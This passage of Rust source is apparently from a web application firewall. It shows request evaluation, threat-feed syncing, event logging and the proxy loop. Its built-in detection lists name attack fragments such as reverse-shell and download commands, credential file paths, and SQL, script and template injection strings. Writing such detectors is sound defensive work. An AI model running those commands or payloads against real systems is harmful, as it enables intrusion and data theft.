            Ok(o) => errors.push(format!("{u}: curl rc={:?}", o.status.code())),
            Err(e) => errors.push(format!("{u}: {e}")),
        }
    }
    let entries = parse_threat_feed_lines(&combined, 5000);
    if entries.is_empty() && !errors.is_empty() {
        return Err(errors.join("; "));
    }
    if let Some(p) = Path::new(WAF_THREAT_IPS_FILE).parent() {
        let _ = fs::create_dir_all(p);
    }
    write_atomic_file(WAF_THREAT_IPS_FILE, &format!("{}\n", entries.join("\n")))?;
    if let Ok(mut g) = shared().threat_ips.write() {
        *g = entries.clone();
    }
    Ok(serde_json::json!({ "feeds": synced_feeds, "entries": entries.len(), "errors": errors }))
}

pub fn evaluate_request(
    cfg: &WafConfig,
    site: &WafSite,
    client_ip: &str,
    method: &str,
    uri: &str,
    headers: &[(String, String)],
    body_preview: &str,
    rate_exceeded: bool,
    client_country: Option<&str>,
) -> WafDecision {
    let parsed_ip = client_ip.parse::<IpAddr>().ok().map(normalize_ip);
    let ua = headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("user-agent"))
        .map(|(_, v)| v.as_str())
        .unwrap_or("");
    let (path_raw, query_raw) = match uri.split_once('?') {
        Some((p, q)) => (p, q),
        None => (uri, ""),
    };
    let path_norm = normalize_inspect(path_raw);
    let query_norm = normalize_inspect(query_raw);
    let uri_norm = normalize_inspect(uri);
    let ua_norm = ua.to_ascii_lowercase();
    let body_norm = normalize_inspect(body_preview);
    let header_blob = headers
        .iter()
        .map(|(k, v)| format!("{}: {}", k.to_ascii_lowercase(), v.to_ascii_lowercase()))
        .collect::<Vec<_>>()
        .join("\n");

    // 1-3: Whitelists always allow immediately
    if let Some(ip) = parsed_ip {
        if cfg.lists.ip_white.iter().any(|e| ip_in_cidr(ip, &e.value)) {
            return WafDecision { action: "allow".into(), risk_type: String::new(), rule_id: "ip_white".into(), rule_name: "IP Whitelist".into(), status_code: 200 };
        }
    }
    if cfg.lists.url_white.iter().any(|e| wildcard_match(&e.value, &path_norm)) {
        return WafDecision { action: "allow".into(), risk_type: String::new(), rule_id: "url_white".into(), rule_name: "URL Whitelist".into(), status_code: 200 };
    }
    if !ua_norm.is_empty() && cfg.lists.ua_white.iter().any(|e| wildcard_match(&e.value, &ua_norm)) {
        return WafDecision { action: "allow".into(), risk_type: String::new(), rule_id: "ua_white".into(), rule_name: "UA Whitelist".into(), status_code: 200 };
    }

    let eff_action = mode_action(&site.mode);
    // 4-6: Blacklists
    if let Some(ip) = parsed_ip {
        if let Some(e) = cfg.lists.ip_black.iter().find(|e| ip_in_cidr(ip, &e.value)) {
            return WafDecision { action: eff_action, risk_type: "ip_blacklist".into(), rule_id: e.id.clone(), rule_name: format!("IP Blacklist ({})", e.value), status_code: cfg.block_status };
        }
    }
    if let Some(e) = cfg.lists.url_black.iter().find(|e| wildcard_match(&e.value, &path_norm)) {
        return WafDecision { action: eff_action, risk_type: "url_blacklist".into(), rule_id: e.id.clone(), rule_name: format!("URL Blacklist ({})", e.value), status_code: cfg.block_status };
    }
    if !ua_norm.is_empty() {
        if let Some(e) = cfg.lists.ua_black.iter().find(|e| wildcard_match(&e.value, &ua_norm)) {
            return WafDecision { action: eff_action, risk_type: "ua_blacklist".into(), rule_id: e.id.clone(), rule_name: format!("UA Blacklist ({})", e.value), status_code: cfg.block_status };
        }
    }

    if site.mode == "off" {
        return WafDecision { action: "allow".into(), risk_type: String::new(), rule_id: String::new(), rule_name: String::new(), status_code: 200 };
    }

    // 6.5: Geo-blocking (global + per-site ISO-2 list)
    if let Some(cc_raw) = client_country {
        let cc = cc_raw.trim().to_ascii_uppercase();
        if !cc.is_empty()
            && !site_rule_disabled(site, "geo_block")
            && (cfg.blocked_countries.iter().any(|c| c.eq_ignore_ascii_case(&cc))
                || site.blocked_countries.iter().any(|c| c.eq_ignore_ascii_case(&cc)))
        {
            return WafDecision { action: eff_action, risk_type: "geo_block".into(), rule_id: "builtin-geo".into(), rule_name: format!("Blocked country ({cc})"), status_code: cfg.block_status };
        }
    }

    // Per-site path exceptions bypass L7 signatures while keeping blacklists & geo-block active.
    if site.allow_paths.iter().any(|p| wildcard_match(p, &path_norm)) {
        return WafDecision { action: "allow".into(), risk_type: String::new(), rule_id: "site_allow_path".into(), rule_name: "Site Path Exception".into(), status_code: 200 };
    }

    // 7: Custom rules
    for r in cfg.custom_rules.iter().filter(|r| r.enabled && !site_rule_disabled(site, &r.id)) {
        let hit = match r.field.as_str() {
            "uri" => wildcard_match(&r.pattern, &path_norm),
            "query" => wildcard_match(&r.pattern, &query_norm),
            "ua" => wildcard_match(&r.pattern, &ua_norm),
            "header" => wildcard_match(&r.pattern, &header_blob),
            "body" => wildcard_match(&r.pattern, &body_norm),
            _ => wildcard_match(&r.pattern, &uri_norm) || wildcard_match(&r.pattern, &ua_norm) || wildcard_match(&r.pattern, &body_norm),
        };
        if hit {
            let act = if site.mode == "log" { "log".into() } else { r.action.clone() };
            return WafDecision { action: act, risk_type: r.risk_type.clone(), rule_id: r.id.clone(), rule_name: r.name.clone(), status_code: cfg.block_status };
        }
    }

    // 8: Built-in high-signal L7 signatures (respecting per-site disabled_rules & optional anomaly_threshold)
    let mut anomaly_score = 0u32;
    let mut hits_names: Vec<String> = Vec::new();
    let mut first_risk = String::new();
    let mut first_id = String::new();
    let mut first_name = String::new();
    let mut first_status = cfg.block_status;
    macro_rules! l7_hit {
        ($risk:expr, $id:expr, $name:expr, $status:expr) => {{
            let risk_s: String = $risk.into();
            let id_s: String = $id.into();
            let name_s: String = $name.into();
            if cfg.anomaly_threshold == 0 {
                return WafDecision { action: eff_action.clone(), risk_type: risk_s, rule_id: id_s, rule_name: name_s, status_code: $status };
            }
            anomaly_score = anomaly_score.saturating_add(rule_weight(&risk_s));
            hits_names.push(risk_s.clone());
            if first_risk.is_empty() {
                first_risk = risk_s;
                first_id = id_s;
                first_name = name_s;
                first_status = $status;
            }
        }};
    }

    if !site.allowed_methods.is_empty() {
        let m_up = method.to_ascii_uppercase();
        if !site.allowed_methods.iter().any(|x| x.eq_ignore_ascii_case(&m_up)) {
            return WafDecision { action: eff_action, risk_type: "method".into(), rule_id: "site-method".into(), rule_name: format!("Disallowed HTTP method {m_up}"), status_code: 405 };
        }
    }

    let combined = format!("{uri_norm}\n{body_norm}");
    if cfg.rules.bad_methods && !site_rule_disabled(site, "method") && matches!(method.to_ascii_uppercase().as_str(), "TRACE" | "TRACK" | "DEBUG") {
        l7_hit!("method", "builtin-method", format!("Blocked HTTP method {method}"), 405);
    }
    if cfg.rules.scanner_ua && !site_rule_disabled(site, "scanner") && !ua_norm.is_empty() {
        const SCANNERS: &[&str] = &["sqlmap", "nikto", "acunetix", "nessus", "masscan", "zgrab", "nuclei", "wpscan", "dirbuster", "gobuster"];
        if let Some(s) = SCANNERS.iter().find(|s| ua_norm.contains(*s)) {
            l7_hit!("scanner", "builtin-scanner", format!("Scanner User-Agent ({s})"), cfg.block_status);
        }
    }
    if !site_rule_disabled(site, "xxe") {
        const XXE: &[&str] = &["<!entity", "system \"file://", "system 'file://", "system \"http://"];
        if let Some(s) = XXE.iter().find(|s| combined.contains(*s)) {
            l7_hit!("xxe", "builtin-xxe", format!("XML external entity ({s})"), cfg.block_status);
        }
    }
    if cfg.rules.lfi && !site_rule_disabled(site, "lfi") {
        const LFI: &[&str] = &["../", "..\\", "\0", "%00", "/etc/passwd", "/etc/shadow", "/proc/self/environ", "php://filter", "php://input", "expect://", "data://text/html", "file:///", ".htaccess", "/.env"];
        if let Some(s) = LFI.iter().find(|s| combined.contains(*s)) {
            l7_hit!("lfi", "builtin-lfi", format!("Path traversal / LFI ({s})"), cfg.block_status);
        }
    }
    if cfg.rules.sqli && !site_rule_disabled(site, "sqli") {
        const SQLI: &[&str] = &["union select", "union all select", " or 1=1", "' or '", "1' or '1'='1", "having 1=1", "group_concat(", "sleep(", "benchmark(", "waitfor delay", "information_schema", "load_file(", "into outfile", "xp_cmdshell", "drop table ", "alter table "];
        if let Some(s) = SQLI.iter().find(|s| combined.contains(*s)) {
            l7_hit!("sqli", "builtin-sqli", format!("SQL injection pattern ({s})"), cfg.block_status);
        }
    }
    if cfg.rules.xss && !site_rule_disabled(site, "xss") {
        const XSS: &[&str] = &["<script", "javascript:", "vbscript:", "data:text/html", "onerror=", "onload=", "onclick=", "onmouseover=", "onfocus=", "ontoggle=", "onanimationstart=", "srcdoc=", "document.cookie", "<iframe", "<object", "<embed", "<svg/onload", "<svg onload"];
        if let Some(s) = XSS.iter().find(|s| combined.contains(*s)) {
            l7_hit!("xss", "builtin-xss", format!("XSS pattern ({s})"), cfg.block_status);
        }
    }
    if cfg.rules.rce && !site_rule_disabled(site, "rce") {
        const RCE: &[&str] = &["; cat /etc", ";cat /etc", "| cat /etc", "|cat /etc", "; id", "| id", "&& whoami", "&&whoami", "; whoami", ";whoami", "; uname", ";uname", "| bash", "|bash", "/bin/sh -c", "/bin/bash -c", "nc -e ", "mkfifo ", "socat tcp", "curl http", "wget http", "chmod +x", "python -c", "perl -e", "powershell -enc", "shell_exec(", "passthru(", "base64_decode("];
        if let Some(s) = RCE.iter().find(|s| combined.contains(*s)) {
            l7_hit!("rce", "builtin-rce", format!("Command injection ({s})"), cfg.block_status);
        }
    }
    if !site_rule_disabled(site, "deser") {
        const DESER: &[&str] = &["phar://", "expect://", "gopher://", "dict://", "php://input", "php://filter", "o:8:\"stdclass\"", "aced0005", "ro0abx"];
        if let Some(s) = DESER.iter().find(|s| combined.contains(*s)) {
            l7_hit!("deser", "builtin-deser", format!("Deserialization or stream wrapper ({s})"), cfg.block_status);
        }
    }
    if !site_rule_disabled(site, "crlf") {
        let raw_lc = format!("{}\n{}", uri.to_ascii_lowercase(), body_preview.to_ascii_lowercase());
        const CRLF: &[&str] = &["\r\nset-cookie:", "\r\nlocation:", "%0d%0aset-cookie:", "%0d%0alocation:", "%0d%0a%0d%0a"];
        if let Some(s) = CRLF.iter().find(|s| combined.contains(*s) || raw_lc.contains(*s)) {
            l7_hit!("crlf", "builtin-crlf", format!("CRLF header injection ({s})"), cfg.block_status);
        }
    }
    if !site_rule_disabled(site, "jndi") && combined.contains("${jndi:") {
        l7_hit!("jndi", "builtin-jndi", "Log4Shell JNDI lookup", cfg.block_status);
    }
    if !site_rule_disabled(site, "ssti") {
        const SSTI: &[&str] = &["{{7*7}}", "${7*7}", "#{7*7}", "<%=", "{{config", "{{self.__", "{{request."];
        if let Some(s) = SSTI.iter().find(|s| combined.contains(*s)) {
            l7_hit!("ssti", "builtin-ssti", format!("Template injection ({s})"), cfg.block_status);
        }
    }
    if !site_rule_disabled(site, "nosqli") {
        const NOSQLI: &[&str] = &["\"$ne\"", "\"$gt\"", "\"$lt\"", "\"$where\"", "\"$regex\""];
        if let Some(s) = NOSQLI.iter().find(|s| combined.contains(*s)) {
            l7_hit!("nosqli", "builtin-nosqli", format!("NoSQL injection operator ({s})"), cfg.block_status);
        }
    }
    if !site_rule_disabled(site, "proto") {
        const PROTO: &[&str] = &["__proto__", "constructor.prototype", "constructor[\"prototype\"]"];
        if let Some(s) = PROTO.iter().find(|s| combined.contains(*s)) {
            l7_hit!("proto", "builtin-proto", format!("Prototype pollution ({s})"), cfg.block_status);
        }
    }
    if cfg.rules.ssrf && !site_rule_disabled(site, "ssrf") {
        const SSRF: &[&str] = &["169.254.169.254", "169.254.170.2", "metadata.google.internal", "metadata.azure", "100.100.100.200", "fd00:ec2::254", "0xa9fea9fe", "2852039166"];
        if let Some(s) = SSRF.iter().find(|s| combined.contains(*s)) {
            l7_hit!("ssrf", "builtin-ssrf", format!("SSRF metadata target ({s})"), cfg.block_status);
        }
    }
    if anomaly_score > 0 {
        let act = if anomaly_score >= cfg.anomaly_threshold { eff_action.clone() } else { "log".into() };
        return WafDecision {
            action: act,
            risk_type: first_risk,
            rule_id: first_id,
            rule_name: format!("Anomaly score {anomaly_score}/{} ({}) [{}]", cfg.anomaly_threshold, hits_names.join("+"), first_name),
            status_code: first_status,
        };
    }
    if cfg.rules.cc_limit && !site_rule_disabled(site, "cc") && rate_exceeded {
        return WafDecision { action: eff_action, risk_type: "cc".into(), rule_id: "builtin-cc".into(), rule_name: format!("Rate limit exceeded ({}/min)", site.rate_limit_rpm), status_code: 429 };
    }

    WafDecision { action: "allow".into(), risk_type: String::new(), rule_id: String::new(), rule_name: String::new(), status_code: 200 }
}

fn record_event(event: WafEvent, max_events: usize) {
    let st = shared();
    let _g = st.events_lock.lock().ok();
    if let Some(parent) = Path::new(WAF_EVENTS_FILE).parent() {
        let _ = fs::create_dir_all(parent);
    }
    if let Ok(line) = serde_json::to_string(&event) {
        if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(WAF_EVENTS_FILE) {
            let _ = writeln!(f, "{line}");
        }
    }
    if let Ok(raw) = fs::read_to_string(WAF_EVENTS_FILE) {
        let lines: Vec<&str> = raw.lines().filter(|l| !l.trim().is_empty()).collect();
        if lines.len() > max_events + 250 {
            let keep = &lines[lines.len() - max_events..];
            let _ = write_atomic_file(WAF_EVENTS_FILE, &format!("{}\n", keep.join("\n")));
        }
    }
}

pub fn read_events(limit: usize, action_filter: &str, risk_filter: &str, q: &str) -> Vec<WafEvent> {
    let raw = fs::read_to_string(WAF_EVENTS_FILE).unwrap_or_default();
    let act_f = action_filter.trim().to_ascii_lowercase();
    let risk_f = risk_filter.trim().to_ascii_lowercase();
    let q_f = q.trim().to_ascii_lowercase();
    let mut events: Vec<WafEvent> = raw
        .lines()
        .rev()
        .filter_map(|l| serde_json::from_str::<WafEvent>(l).ok())
        .filter(|e| {
            if !act_f.is_empty() && act_f != "all" && e.action != act_f {
                return false;
            }
            if !risk_f.is_empty() && risk_f != "all" && !e.risk_type.eq_ignore_ascii_case(&risk_f) {
                return false;
            }
            if !q_f.is_empty() {
                let hay = format!("{} {} {} {} {} {}", e.client_ip, e.host, e.uri, e.rule_name, e.risk_type, e.country).to_ascii_lowercase();
                if !hay.contains(&q_f) {
                    return false;
                }
            }
            true
        })
        .take(limit.clamp(1, 2000))
        .collect();
    events.shrink_to_fit();
    events
}

pub fn clear_events() -> Result<(), String> {
    let st = shared();
    let _g = st.events_lock.lock().map_err(|_| "lock poisoned")?;
    let _ = fs::remove_file(WAF_EVENTS_FILE);
    let epoch = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or_else(|_| now_secs());
    if let Ok(mut s) = st.stats.lock() {
        *s = WafStats { reset_epoch: epoch, ..Default::default() };
        save_stats_disk(&s);
    }
    Ok(())
}

fn top_n(map: HashMap<String, (u64, String)>, n: usize) -> Vec<WafTopItem> {
    let mut items: Vec<WafTopItem> = map
        .into_iter()
        .map(|(key, (count, extra))| WafTopItem { key, count, extra })
        .collect();
    items.sort_by(|a, b| b.count.cmp(&a.count).then_with(|| a.key.cmp(&b.key)));
    items.truncate(n);
    items
}

pub fn build_overview(cfg: &WafConfig, stats: &WafStats, events: &[WafEvent], status: WafRuntimeStatus, now_sec: u64) -> WafOverview {
    let mut ip_map: HashMap<String, (u64, String)> = HashMap::new();
    let mut type_map: HashMap<String, (u64, String)> = HashMap::new();
    let mut uri_map: HashMap<String, (u64, String)> = HashMap::new();
    let mut country_map: HashMap<String, (u64, String)> = HashMap::new();
    let mut geo_map: HashMap<String, WafGeoPoint> = HashMap::new();
    let mut buckets = vec![0u64; 24];
    let cur_hour = now_sec / 3600;

    for e in events {
        let ip_entry = ip_map.entry(e.client_ip.clone()).or_insert((0, e.country.clone()));
        ip_entry.0 += 1;
        type_map.entry(e.risk_type.clone()).or_insert((0, String::new())).0 += 1;
        let path_only = e.uri.split('?').next().unwrap_or(&e.uri).to_string();
        uri_map.entry(path_only).or_insert((0, e.host.clone())).0 += 1;
        if !e.country.is_empty() {
            let label = if e.country_name.is_empty() { e.country.clone() } else { e.country_name.clone() };
            country_map.entry(e.country.clone()).or_insert((0, label.clone())).0 += 1;
            if let (Some(lat), Some(lon)) = (e.lat, e.lon) {
                let pt = geo_map.entry(e.country.clone()).or_insert(WafGeoPoint {
                    country: e.country.clone(),
                    country_name: label,
                    lat,
                    lon,
                    count: 0,
                });
                pt.count += 1;
            }
        }
        let h = e.ts / 3600;
        if cur_hour >= h {
            let diff = cur_hour - h;
            if diff < 24 {
                buckets[23 - diff as usize] += 1;
            }
        }
    }

    let hourly_24h = buckets
        .into_iter()
        .enumerate()
        .map(|(idx, count)| {
            let hr = ((cur_hour.saturating_sub(23 - idx as u64)) % 24) as u8;
            WafTopItem { key: format!("{hr:02}:00"), count, extra: String::new() }
        })
        .collect();

    let mut geo_points: Vec<WafGeoPoint> = geo_map.into_values().collect();
    geo_points.sort_by(|a, b| b.count.cmp(&a.count));

    WafOverview {
        status,
        total_requests: stats.total_requests,
        blocked_requests: stats.blocked_requests,
        logged_requests: stats.logged_requests,
        active_sites: cfg.sites.iter().filter(|s| s.enabled && s.mode != "off").count(),
        total_sites: cfg.sites.len(),
        banned_ips: cfg.lists.ip_black.len(),
        temp_bans: list_temp_bans(),
        top_ips: top_n(ip_map, 8),
        top_types: top_n(type_map, 8),
        top_uris: top_n(uri_map, 8),
        hourly_24h,
        countries: top_n(country_map, 10),
        geo_points,
        recent_events: events.iter().take(20).cloned().collect(),
    }
}

pub fn get_overview() -> WafOverview {
    let cfg = get_config();
    let stats = get_stats();
    let events = read_events(2000, "all", "all", "");
    build_overview(&cfg, &stats, &events, get_runtime_status(), now_secs())
}

pub fn get_stats() -> WafStats {
    if read_external_status().is_some() {
        return load_stats_disk();
    }
    shared().stats.lock().map(|g| g.clone()).unwrap_or_default()
}

fn load_tls_acceptor(cert_path: &str, key_path: &str) -> Result<TlsAcceptor, String> {
    let cert_file = fs::File::open(cert_path).map_err(|e| format!("cert open: {e}"))?;
    let mut cr = std::io::BufReader::new(cert_file);
    let certs: Vec<_> = rustls_pemfile::certs(&mut cr)
        .collect::<Result<Vec<_>, _>>()
        .map_err(|e| format!("cert parse: {e}"))?;
    if certs.is_empty() {
        return Err("No certificates found in TLS cert file".into());
    }
    let key_file = fs::File::open(key_path).map_err(|e| format!("key open: {e}"))?;
    let mut kr = std::io::BufReader::new(key_file);
    let key = rustls_pemfile::private_key(&mut kr)
        .map_err(|e| format!("key parse: {e}"))?
        .ok_or_else(|| "No private key found in TLS key file".to_string())?;
    #[allow(deprecated)]
    let cfg = ServerConfig::builder()
        .with_no_client_auth()
        .with_single_cert(certs, key)
        .map_err(|e| format!("tls config: {e}"))?;
    Ok(TlsAcceptor::from(Arc::new(cfg)))
}

fn config_mtime() -> Option<SystemTime> {
    fs::metadata(WAF_CONFIG_FILE).ok().and_then(|m| m.modified().ok())
}

fn reload_from_disk() {
    let cfg = load_config_disk();
    let geoip = load_geoip_csv(&cfg.geoip_csv_path);
    let geo_len = geoip.len();
    let st = shared();
    if let Ok(mut g) = st.config.write() {
        *g = cfg;
    }
    if let Ok(mut g) = st.geoip.write() {
        *g = geoip;
    }
    if let Ok(mut rt) = st.runtime.lock() {
        rt.geoip_loaded = geo_len;
    }
    st.notify.notify_waiters();
}

/// Embedded loop run inside `cero-daemon`; yields port completely when standalone `cero-waf` is alive.
pub async fn run_waf_proxy_loop_managed() {
    loop {
        if read_external_status().is_some() {
            tokio::time::sleep(Duration::from_secs(3)).await;
            continue;
        }
        run_waf_proxy_loop_inner("embedded", true).await;
    }
}

/// Standalone daemon loop run by `/usr/bin/cero-waf` with config mtime watcher & status heartbeat.
pub async fn run_waf_standalone() {
    let st = shared();
    let watcher_st = st.clone();
    tokio::spawn(async move {
        let mut last_cfg = config_mtime();
        let mut last_bans = fs::metadata(WAF_TEMP_BANS_FILE).ok().and_then(|m| m.modified().ok());
        let mut last_cert = {
            let c0 = get_config();
            let (cp, _) = effective_tls_paths(&c0);
            fs::metadata(&cp).ok().and_then(|m| m.modified().ok())
        };
        loop {
            tokio::time::sleep(Duration::from_secs(1)).await;
            let cur_cfg = config_mtime();
            if cur_cfg != last_cfg {
                last_cfg = cur_cfg;
                reload_from_disk();
            }
            let (cp, _) = effective_tls_paths(&get_config());
            let cur_cert = fs::metadata(&cp).ok().and_then(|m| m.modified().ok());
            if cur_cert != last_cert {
                last_cert = cur_cert;
                watcher_st.notify.notify_waiters();
            }
            let cur_bans = fs::metadata(WAF_TEMP_BANS_FILE).ok().and_then(|m| m.modified().ok());
            if cur_bans != last_bans {
                last_bans = cur_bans;
                let disk = load_temp_bans_disk();
                if let Ok(mut b) = watcher_st.temp_bans.lock() {
                    *b = disk;
                }
            }
            // Cross-process Clear Logs sync via reset_epoch
            let disk_stats = load_stats_disk();
            if let Ok(mut s) = watcher_st.stats.lock() {
                if disk_stats.reset_epoch != s.reset_epoch && disk_stats.reset_epoch > s.reset_epoch {
                    *s = disk_stats;
                }
            }
            // Expire temp bans and resync nftables only when an entry expired
            let now = now_secs();
            let expired_snapshot = watcher_st.temp_bans.lock().ok().and_then(|mut b| {
                let before = b.len();
                b.retain(|_, v| v.expires_at > now);
                if b.len() != before { Some(b.clone()) } else { None }
            });
            if let Some(remaining) = expired_snapshot {
                save_temp_bans_disk(&remaining);
                let cfg = get_config();
                if cfg.auto_ban_sync_nft {
                    sync_waf_ban_nft(&cfg, &remaining);
                }
            }
            if let Ok(mut rt) = watcher_st.runtime.lock() {
                rt.mode = "standalone".into();
                rt.updated_at = now_secs();
                write_external_status(&rt);
            }
        }
    });
    run_waf_proxy_loop_inner("standalone", false).await;
}

pub async fn run_waf_proxy_loop() {
    run_waf_proxy_loop_inner("embedded", false).await;
}

async fn run_waf_proxy_loop_inner(mode_label: &str, yield_to_external: bool) {
    let st = shared();
    loop {
        if yield_to_external && read_external_status().is_some() {
            return;
        }
        let cfg = get_config();
        let update_rt = |running: bool, listen: String, err: String, tls: bool| {
            if let Ok(mut rt) = st.runtime.lock() {
                rt.running = running;
                rt.listen_addr = listen;
                rt.last_error = err;
                rt.mode = mode_label.into();
                rt.tls_enabled = tls;
                rt.updated_at = now_secs();
                if mode_label == "standalone" {
                    write_external_status(&rt);
                }
            }
        };
        if !cfg.enabled {
            update_rt(false, cfg.listen_addr.clone(), String::new(), cfg.tls_enabled);
            tokio::select! {
                _ = st.notify.notified() => {},
                _ = tokio::time::sleep(Duration::from_secs(2)) => {},
            }
            continue;
        }
        let (eff_cert, eff_key) = effective_tls_paths(&cfg);
        let tls_acceptor = if cfg.tls_enabled {
            match load_tls_acceptor(&eff_cert, &eff_key) {
                Ok(a) => Some(a),
                Err(e) => {
                    update_rt(false, cfg.listen_addr.clone(), format!("TLS error: {e}"), true);
                    eprintln!("cero-waf TLS load failed: {e}");
                    tokio::select! {
                        _ = st.notify.notified() => {},
                        _ = tokio::time::sleep(Duration::from_secs(5)) => {},
                    }
                    continue;
                }
            }
        } else {
            None
        };
        let addr_s = cfg.listen_addr.clone();
        let listener = match TcpListener::bind(&addr_s).await {
            Ok(l) => l,
            Err(e) => {
                update_rt(false, addr_s.clone(), format!("Bind {addr_s} failed: {e}"), cfg.tls_enabled);
                eprintln!("cero-waf failed to bind {addr_s}: {e}");
                tokio::select! {
                    _ = st.notify.notified() => {},
                    _ = tokio::time::sleep(Duration::from_secs(5)) => {},
                }
                continue;
            }
        };
        update_rt(true, addr_s.clone(), String::new(), cfg.tls_enabled);
        let conn_sem = Arc::new(Semaphore::new(cfg.max_concurrent_conns.clamp(16, 4096)));
        let max_conns_cur = cfg.max_concurrent_conns;
        let tls_sig = (cfg.tls_enabled, cfg.tls_use_cero_cert, eff_cert.clone(), eff_key.clone());
        let cert_mtime_start = fs::metadata(&eff_cert).ok().and_then(|m| m.modified().ok());
        let scheme = if tls_acceptor.is_some() { "https" } else { "http" };
        println!("cero-waf ({mode_label}) listening on {scheme}://{addr_s} (max_conns={max_conns_cur})");
        loop {
            tokio::select! {
                _ = st.notify.notified() => {
                    let next = get_config();
                    let (nc, nk) = effective_tls_paths(&next);
                    let next_tls = (next.tls_enabled, next.tls_use_cero_cert, nc.clone(), nk);
                    let cur_mt = fs::metadata(&nc).ok().and_then(|m| m.modified().ok());
                    if !next.enabled || next.listen_addr != addr_s || next.max_concurrent_conns != max_conns_cur || next_tls != tls_sig || (next.tls_enabled && cur_mt != cert_mtime_start) {
                        break;
                    }
                }
                _ = tokio::time::sleep(Duration::from_secs(3)), if yield_to_external => {
                    if read_external_status().is_some() {
                        return;
                    }
                }
                accepted = listener.accept() => {
                    let Ok((mut stream, peer)) = accepted else { continue };
                    let Ok(permit) = conn_sem.clone().try_acquire_owned() else {
                        write_http_json(&mut stream, 503, "Service Unavailable", r#"{"error":"WAF concurrency limit reached"}"#).await;
                        continue;
                    };
                    let st_c = st.clone();
                    let acc_c = tls_acceptor.clone();
                    tokio::spawn(async move {
                        let _permit = permit;
                        if let Some(acc) = acc_c {
                            if let Ok(Ok(tls_stream)) = tokio::time::timeout(Duration::from_secs(10), acc.accept(stream)).await {
                                handle_waf_conn(tls_stream, peer, st_c).await;
                            }
                        } else {
                            handle_waf_conn(stream, peer, st_c).await;
                        }
                    });
                }
            }
        }
    }
}

async fn write_http_json<S: AsyncWrite + Unpin>(stream: &mut S, status: u16, reason: &str, body: &str) {
    let resp = format!(
        "HTTP/1.1 {status} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\nX-Cero-WAF: 1\r\n\r\n{body}",
        body.len()
    );
    let _ = stream.write_all(resp.as_bytes()).await;
}

async fn write_challenge_html<S: AsyncWrite + Unpin>(stream: &mut S, cookie_val: &str) {
    let body = format!(
        "<!doctype html><meta charset=utf-8><title>Checking browser</title>\
        <p>Verifying request...</p>\
        <script>document.cookie=\"_cero_waf_ok={cookie_val}; Path=/; Max-Age=1800; SameSite=Lax\";location.reload();</script>"
    );
    let resp = format!(
        "HTTP/1.1 503 Service Unavailable\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: no-store\r\nContent-Length: {}\r\nConnection: close\r\nX-Cero-WAF: challenge\r\n\r\n{body}",
        body.len()
    );
    let _ = stream.write_all(resp.as_bytes()).await;
}

async fn read_line_buffered<R: AsyncRead + Unpin>(
    stream: &mut R,
    buf: &mut Vec<u8>,
    pos: &mut usize,
    max_line: usize,
) -> Result<String, u16> {
    let mut tmp = [0u8; 2048];
    loop {
        if let Some(rel) = buf[*pos..].windows(2).position(|w| w == b"\r\n") {
            let line = String::from_utf8_lossy(&buf[*pos..*pos + rel]).to_string();
            *pos += rel + 2;
            return Ok(line);
        }
        if buf.len() - *pos > max_line {
            return Err(400);
        }
        let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(10), stream.read(&mut tmp)).await else {
            return Err(408);
        };
        if n == 0 {
            return Err(400);
        }
        buf.extend_from_slice(&tmp[..n]);
    }
}

async fn read_chunked_prefix<R: AsyncRead + Unpin>(
    stream: &mut R,
    leftover: &[u8],
    max_body: usize,
    inspect_limit: usize,
) -> Result<(Vec<u8>, Vec<u8>, bool), u16> {
    // Returns (decoded_preview_or_full, raw_remainder_for_stream, done).
    let mut raw = leftover.to_vec();
    let mut pos = 0usize;
    let mut out = Vec::new();
    let mut tmp = [0u8; 4096];
    loop {
        let size_line = read_line_buffered(stream, &mut raw, &mut pos, 256).await?;
        let hex_part = size_line.split(';').next().unwrap_or("").trim();
        let chunk_len = usize::from_str_radix(hex_part, 16).map_err(|_| 400u16)?;
        if chunk_len == 0 {
            loop {
                let tr = read_line_buffered(stream, &mut raw, &mut pos, 4096).await?;
                if tr.is_empty() {
                    break;
                }
            }
            return Ok((out, Vec::new(), true));
        }
        if out.len().saturating_add(chunk_len) > max_body {
            return Err(413);
        }
        if out.len().saturating_add(chunk_len) > inspect_limit {
            // Preserve the unread chunk size header + buffered bytes to stream directly to upstream.
            let mut rem = format!("{size_line}\r\n").into_bytes();
            rem.extend_from_slice(&raw[pos..]);
            return Ok((out, rem, false));
        }
        let need_total = pos + chunk_len + 2;
        while raw.len() < need_total {
            let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(15), stream.read(&mut tmp)).await else {
                return Err(408);
            };
            if n == 0 {
                return Err(400);
            }
            raw.extend_from_slice(&tmp[..n]);
        }
        if &raw[pos + chunk_len..pos + chunk_len + 2] != b"\r\n" {
            return Err(400);
        }
        out.extend_from_slice(&raw[pos..pos + chunk_len]);
        pos += chunk_len + 2;
        if pos > 8192 {
            raw.drain(..pos);
            pos = 0;
        }
    }
}

async fn write_chunk<W: AsyncWrite + Unpin>(dst: &mut W, data: &[u8]) -> Result<(), ()> {
    let head = format!("{:x}\r\n", data.len());
    dst.write_all(head.as_bytes()).await.map_err(|_| ())?;
    dst.write_all(data).await.map_err(|_| ())?;
    dst.write_all(b"\r\n").await.map_err(|_| ())
}

async fn stream_chunked_tail<R: AsyncRead + Unpin, W: AsyncWrite + Unpin>(
    src: &mut R,
    dst: &mut W,
    initial_raw: &[u8],
    already_sent: usize,
    max_body: usize,
) -> Result<(), u16> {
    let mut raw = initial_raw.to_vec();
    let mut pos = 0usize;
    let mut sent = already_sent;
    let mut tmp = [0u8; 8192];
    loop {
        let size_line = read_line_buffered(src, &mut raw, &mut pos, 256).await?;
        let hex_part = size_line.split(';').next().unwrap_or("").trim();
        let chunk_len = usize::from_str_radix(hex_part, 16).map_err(|_| 400u16)?;
        if chunk_len == 0 {
            loop {
                let tr = read_line_buffered(src, &mut raw, &mut pos, 4096).await?;
                if tr.is_empty() {
                    break;
                }
            }
            dst.write_all(b"0\r\n\r\n").await.map_err(|_| 502u16)?;
            return Ok(());
        }
        if sent.saturating_add(chunk_len) > max_body {
            return Err(413);
        }
        let head = format!("{:x}\r\n", chunk_len);
        dst.write_all(head.as_bytes()).await.map_err(|_| 502u16)?;
        let mut left = chunk_len;
        while left > 0 {
            if pos < raw.len() {
